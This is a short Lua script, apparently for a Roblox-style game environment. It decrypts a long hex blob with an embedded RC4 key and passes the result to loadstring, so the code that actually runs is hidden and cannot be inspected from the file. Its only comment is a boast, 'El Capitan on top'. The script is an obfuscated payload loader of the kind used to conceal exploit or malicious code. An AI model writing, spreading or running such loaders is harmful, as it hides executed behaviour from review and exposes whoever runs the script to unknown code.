--[[ ⚓ El Capitan on top ]]
local k="76b0691c504f21c98c4b9bd8d9b9aefdf684eb14c0c747ec8c09c1f4ec0bfe33"
local d="c2cb493c4a1f0e4f719e1fc8f5b8830629cc2847ab9303e4f66571427f3a2c060cfdf90aac45cad231ae8263808f70bf760fbc8c3b829476c8853d0c5ca63edfe631ba0ae180eef2858862ae5c2a3db71493e35ebb919bbbbe00893d36e2ed1eb33e3942f497c2dddb086c29722396ad0222ac0bbfcaa0adc600a69ec1b5876245e1ead796f16ea5e5f9a05480442c3970c789680cba71c0c92a20767389b30af7af267218b4267526f65225e59c3f52f430771f2ee8a390a6109ae223c24afd44f8451170a861f4eeb297954886886be8ea96253c2ca873dd56a3eb079446713e6f75c889a32efbf07701c28598612d6fdea98dbe78e0923acdcb069469c8a68c439c890cdf9539abb67fb2bc8ba96aa9fea169066d01022746756827843e89557096d2f79b4ee79833c226ad0f7e19a108f0613158e1c2ba11094047225c3df980719212498713a3d9bff5ec3ce0155ebec654947aa3db34c322fd54e923a820d9b77d2307bf53b6205dcbc7836017990d76d69180a52fe54312c3ae8f61d41f698101411ee0a4baae373b1d5ba65bcd5cbd80772405d6ac8fd3595419c7f97961956e7bf60ed2c40e63df2dac62d9d368c4edbc1cdf573150f14570f8a5756b9148eccc795d6c5430fe02b239298fe682a04e080a1f44e9b716269252308a684b555d26bf9523754d99a80b639203aa7b09684c0d9657eda34cb01cd544ddc25e731d22a3042f5eed8664ca2de7d3bfd2d90b50a887f9b25b246341f48164"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
